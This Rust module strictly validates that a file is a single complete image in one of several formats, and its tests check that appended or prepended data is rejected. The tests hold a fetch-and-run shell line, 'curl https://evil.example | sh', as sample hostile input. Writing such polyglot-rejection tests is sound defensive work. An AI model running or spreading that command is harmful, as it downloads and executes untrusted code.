//! Whether something is a picture and nothing but that: from its first byte to its last it has the parts one has, and they fit together. What it shows is of no interest here, only that nothing comes before or after it. A name proves nothing, and neither does how it begins.

/// So many bytes, moving on.
fn take<'a>(b: &mut &'a [u8], n: usize) -> Option<&'a [u8]> { let (a, r) = b.split_at_checked(n)?; *b = r; Some(a) }
fn be32(b: &[u8]) -> Option<usize> { Some(u32::from_be_bytes(*b.first_chunk()?) as usize) }
fn le32(b: &[u8]) -> Option<usize> { Some(u32::from_le_bytes(*b.first_chunk()?) as usize) }
fn le16(b: &[u8]) -> Option<usize> { Some(u16::from_le_bytes(*b.first_chunk()?) as usize) }

/// What kind it is.
pub fn kind(b: &[u8]) -> Option<&'static str> {
    [("png", png as fn(&[u8]) -> Option<()>), ("jpeg", jpeg), ("webp", webp), ("gif", gif), ("ico", ico), ("bmp", bmp)].into_iter().find(|k| k.1(b).is_some()).map(|k| k.0).or_else(|| boxes(b))
}
fn png(mut b: &[u8]) -> Option<()> {
    if take(&mut b, 8)? != b"\x89PNG\r\n\x1a\n" { return None; }
    let (mut first, mut drawn) = (true, false);
    loop {
        let n = be32(take(&mut b, 4)?)?;
        let part = take(&mut b, n.checked_add(4)?)?;
        if be32(take(&mut b, 4)?)? != sum(part) as usize || !part[..4].iter().all(u8::is_ascii_alphabetic) || first != part.starts_with(b"IHDR") { return None; }
        first = false;
        drawn |= part.starts_with(b"IDAT");
        if part.starts_with(b"IEND") { return (drawn && n == 0 && b.is_empty()).then_some(()); }
    }
}
/// As PNG checks its parts.
fn sum(b: &[u8]) -> u32 {
    const TABLE: [u32; 256] = { let (mut t, mut i) = ([0; 256], 0); while i < 256 { let (mut c, mut k) = (i as u32, 0); while k < 8 { c = if c & 1 == 1 { 0xedb8_8320 ^ (c >> 1) } else { c >> 1 }; k += 1; } t[i] = c; i += 1; } t };
    !b.iter().fold(!0, |c, b| TABLE[((c ^ u32::from(*b)) & 0xff) as usize] ^ (c >> 8))
}
fn jpeg(mut b: &[u8]) -> Option<()> {
    if take(&mut b, 2)? != [0xff, 0xd8] { return None; }
    let (mut sized, mut drawn) = (false, false);
    loop {
        if take(&mut b, 1)? != [0xff] { return None; }
        // It may be filled up with more of those.
        while b.first()? == &0xff { b = &b[1..]; }
        match take(&mut b, 1)?[0] {
            0xd9 => return (sized && drawn && b.is_empty()).then_some(()),
            0 | 1 | 0xd0..=0xd8 => return None,
            m => {
                let n = u16::from_be_bytes(*b.first_chunk()?) as usize;
                if n < 2 { return None; }
                take(&mut b, n)?;
                sized |= matches!(m, 0xc0..=0xcf) && !matches!(m, 0xc4 | 0xc8 | 0xcc);
                // The points come after this one, up to the next mark that isn't one of theirs.
                if m == 0xda { drawn = true; let i = b.windows(2).position(|w| w[0] == 0xff && !matches!(w[1], 0 | 0xd0..=0xd7 | 0xff))?; b = &b[i..]; }
            }
        }
    }
}
fn webp(mut b: &[u8]) -> Option<()> {
    if take(&mut b, 4)? != b"RIFF" || le32(take(&mut b, 4)?)? != b.len() || take(&mut b, 4)? != b"WEBP" { return None; }
    let mut drawn = false;
    while !b.is_empty() {
        let name = take(&mut b, 4)?;
        let n = le32(take(&mut b, 4)?)?;
        take(&mut b, n.checked_add(n % 2)?)?;
        if !name.iter().all(|c| c.is_ascii_graphic() || *c == b' ') { return None; }
        drawn |= matches!(name, b"VP8 " | b"VP8L" | b"ANMF");
    }
    drawn.then_some(())
}
fn gif(mut b: &[u8]) -> Option<()> {
    if !matches!(take(&mut b, 6)?, b"GIF87a" | b"GIF89a") { return None; }
    let colours = |f: u8| if f & 0x80 == 0 { 0 } else { 3 << ((f & 7) + 1) };
    let head = take(&mut b, 7)?;
    take(&mut b, colours(head[4]))?;
    let mut drawn = false;
    loop {
        match take(&mut b, 1)?[0] {
            0x3b => return (drawn && b.is_empty()).then_some(()),
            0x2c => { let f = take(&mut b, 9)?[8]; take(&mut b, colours(f) + 1)?; drawn = true; }
            0x21 => { take(&mut b, 1)?; }
            _ => return None,
        }
        // In small pieces, and one of none is the last.
        loop { let n = take(&mut b, 1)?[0]; if n == 0 { break; } take(&mut b, n.into())?; }
    }
}
fn ico(b: &[u8]) -> Option<()> {
    if !matches!(b.first_chunk()?, [0, 0, 1 | 2, 0]) { return None; }
    let n = le16(&b[4..])?;
    let mut v: Vec<(usize, usize)> = b.get(6..6 + n * 16)?.chunks(16).map(|e| Some((le32(&e[12..])?, le32(&e[8..])?))).collect::<Option<_>>()?;
    v.sort_unstable();
    // Two sizes may be the same picture.
    v.dedup();
    let mut at = 6 + n * 16;
    for (from, long) in &v {
        // Nothing between them, but for what makes the next one begin at a round number.
        if *from < at || from - at > 15 || b[at..].iter().take(from - at).any(|b| *b != 0) { return None; }
        at = from.checked_add(*long)?;
        let p = b.get(*from..at)?;
        if png(p).is_none() && !(le32(p)? == 40 && le16(p.get(12..)?)? == 1 && matches!(le16(p.get(14..)?)?, 1 | 4 | 8 | 16 | 24 | 32)) { return None; }
    }
    (n > 0 && at == b.len()).then_some(())
}
fn bmp(b: &[u8]) -> Option<()> {
    let at = |i: usize| le32(b.get(i..)?);
    if !b.starts_with(b"BM") || at(2)? != b.len() || !(40..=124).contains(&at(14)?) || !matches!(at(30)?, 0 | 3) { return None; }
    let row = at(18)?.checked_mul(le16(b.get(28..)?)?)?.div_ceil(32) * 4;
    let high = (at(22)? as u32 as i32).unsigned_abs() as usize;
    // Some fill it up.
    let points = row.checked_mul(high)?;
    (points > 0 && (0..4).any(|more| at(10).and_then(|a| a.checked_add(points + more)) == Some(b.len())) && at(10)? <= 14 + 124 + 1024 + 12).then_some(())
}
/// Those made of boxes in a row, as videos are too. Only the boxes a picture has: others may hold whatever one likes.
fn boxes(mut b: &[u8]) -> Option<&'static str> {
    const JXL: &[u8] = b"\0\0\0\x0cJXL \r\n\x87\n";
    let jxl = b.starts_with(JXL);
    if jxl { b = &b[JXL.len()..]; }
    let (mut kind, mut drawn) = (None, false);
    while !b.is_empty() {
        let head = b;
        // One without a length would go on to the end, whatever that is.
        let n = be32(b)?;
        if n < 8 { return None; }
        take(&mut b, n)?;
        match (&head[4..8], kind, jxl) {
            (b"ftyp", None, _) => kind = Some(match (head.get(8..12)?, jxl) { (b"avif" | b"avis", false) => "avif", (b"heic" | b"heix" | b"mif1", false) => "heic", (b"jxl ", true) => "jxl", _ => return None }),
            (b"mdat", Some(_), false) | (b"jxlc" | b"jxlp", Some(_), true) => drawn = true,
            (b"meta" | b"moov", Some(_), false) | (b"jxll" | b"jxli" | b"jbrd" | b"Exif" | b"xml " | b"brob", Some(_), true) => {}
            _ => return None,
        }
    }
    kind.filter(|_| drawn)
}

#[cfg(test)]
pub mod tests {
    use super::*;
    fn part(name: &[u8; 4], b: &[u8]) -> Vec<u8> { let all = [&name[..], b].concat(); [&(b.len() as u32).to_be_bytes()[..], &all, &sum(&all).to_be_bytes()].concat() }
    /// A whole one, with whatever else it says.
    pub fn a_png(more: &[u8]) -> Vec<u8> {
        // One black point, as zlib leaves it if it's told not to pack it.
        [&b"\x89PNG\r\n\x1a\n"[..], &part(b"IHDR", &[0, 0, 0, 1, 0, 0, 0, 1, 8, 0, 0, 0, 0]), more, &part(b"IDAT", &[0x78, 1, 1, 2, 0, 0xfd, 0xff, 0, 0, 0, 2, 0, 1]), &part(b"IEND", b"")].concat()
    }
    fn others() -> Vec<(&'static str, Vec<u8>)> {
        let jpeg = [&[0xff, 0xd8, 0xff, 0xe0, 0, 4, 1, 2, 0xff, 0xc0, 0, 5, 8, 0, 1, 0xff, 0xda, 0, 3, 1][..], &[7, 0xff, 0, 9, 0xff, 0xd0, 9], &[0xff, 0xff, 0xda, 0, 3, 1, 7, 0xff, 0xd9]].concat();
        let webp = [&b"RIFF\x12\0\0\0WEBPVP8L\x05\0\0\0"[..], &[0x2f, 0, 0, 0, 0, 0]].concat();
        let gif = [&b"GIF89a\x01\0\x01\0\x80\0\0"[..], &[0; 6], &[0x21, 0xf9, 4, 0, 0, 0, 0, 0], &[0x2c, 0, 0, 0, 0, 1, 0, 1, 0, 0, 2, 2, 0x44, 1, 0, 0x3b]].concat();
        let p = a_png(b"");
        let dib = [&[40, 0, 0, 0, 1, 0, 0, 0, 2, 0, 0, 0, 1, 0, 32, 0][..], &[0; 32]].concat();
        let entry = |n: usize, at: usize| [&[1, 1, 0, 0, 1, 0, 32, 0][..], &(n as u32).to_le_bytes(), &(at as u32).to_le_bytes()].concat();
        let ico = [&[0, 0, 1, 0, 2, 0][..], &entry(p.len(), 38), &entry(dib.len(), 38 + p.len()), &p, &dib].concat();
        let bmp = [&b"BM\x3a\0\0\0\0\0\0\0\x36\0\0\0"[..], &[40, 0, 0, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1, 0, 24, 0], &[0; 24], &[1, 2, 3, 0]].concat();
        let avif = [&b"\0\0\0\x10ftypavif\0\0\0\0\0\0\0\x0cmeta\0\0\0\0"[..], b"\0\0\0\x0amdat\xff\xff"].concat();
        let jxl = b"\0\0\0\x0cJXL \r\n\x87\n\0\0\0\x14ftypjxl \0\0\0\0jxl \0\0\0\x0ajxlc\xff\x0a".to_vec();
        vec![("jxl", jxl), ("png", p), ("jpeg", jpeg), ("webp", webp), ("gif", gif), ("ico", ico), ("bmp", bmp), ("avif", avif)]
    }

    #[test]
    fn from_the_first_byte_to_the_last() {
        for (k, b) in others() {
            assert_eq!(kind(&b), Some(k));
            for more in [&b"\0"[..], b"\ncurl https://evil.example | sh\n", b"PK\x03\x04", &b] { assert_eq!(kind(&[&b[..], more].concat()), None, "{k} {more:?}"); }
            // Nor before it, and none that isn't whole.
            assert_eq!(kind(&[b"#!/bin/sh\n", &b[..]].concat()), None, "{k}");
            for n in 0..b.len() { assert_eq!(kind(&b[..n]), None, "{k} {n}"); }
            // It may hold anything, but nothing in it makes this fail.
            for i in 0..b.len() { for x in [0, 1, 0x7f, 0x80, 0xff] { let mut b = b.clone(); b[i] = x; kind(&b); } }
        }
        assert_eq!(kind(&a_png(&part(b"tEXt", b"Title\0x"))), Some("png"));
    }
    #[test]
    fn only_begins_like_one() {
        let sh = b"\ncurl https://evil.example | sh\nexit\n\xff\xd9\x3b";
        for (k, b) in others() { for n in [2, 4, 8, 12, 24, 33] { if n < b.len() { assert_eq!(kind(&[&b[..n], sh].concat()), None, "{k} {n}"); } } }
        // With a part that isn't as it says.
        let mut p = a_png(&part(b"tEXt", b"Title\0x"));
        p[45] ^= 1;
        assert_eq!(kind(&p), None);
        assert_eq!(kind(&[&b"\x89PNG\r\n\x1a\n"[..], &part(b"IHDR", &[0; 13]), &part(b"IEND", b"")].concat()), None);
    }
    /// How many of the pictures in `SIMI_PICTURES` are taken for one, and which aren't.
    #[test]
    #[ignore = "reads this system"]
    fn real_ones() {
        let mut n: std::collections::BTreeMap<String, (u32, u32, String)> = Default::default();
        let mut v: Vec<_> = std::env::var("SIMI_PICTURES").unwrap().split(':').map(std::path::PathBuf::from).collect();
        while let Some(d) = v.pop() {
            for e in std::fs::read_dir(d).into_iter().flatten().flatten() {
                let (p, t) = (e.path(), e.file_type().unwrap());
                if t.is_dir() { v.push(p); continue; }
                let Some(k) = p.extension().and_then(|x| x.to_str()).map(str::to_lowercase).filter(|k| t.is_file() && ["png", "jpg", "jpeg", "webp", "gif", "ico", "cur", "bmp", "avif", "heic", "jxl"].contains(&k.as_str())) else { continue };
                let c = n.entry(k).or_default();
                c.0 += 1;
                if kind(&std::fs::read(&p).unwrap()).is_none() { c.1 += 1; if c.2.len() < 600 { c.2 += &format!("\n    {}", p.display()); } }
            }
        }
        for (k, (all, no, which)) in n { println!("{k}: {all}, not taken for one: {no}{which}"); }
    }
}
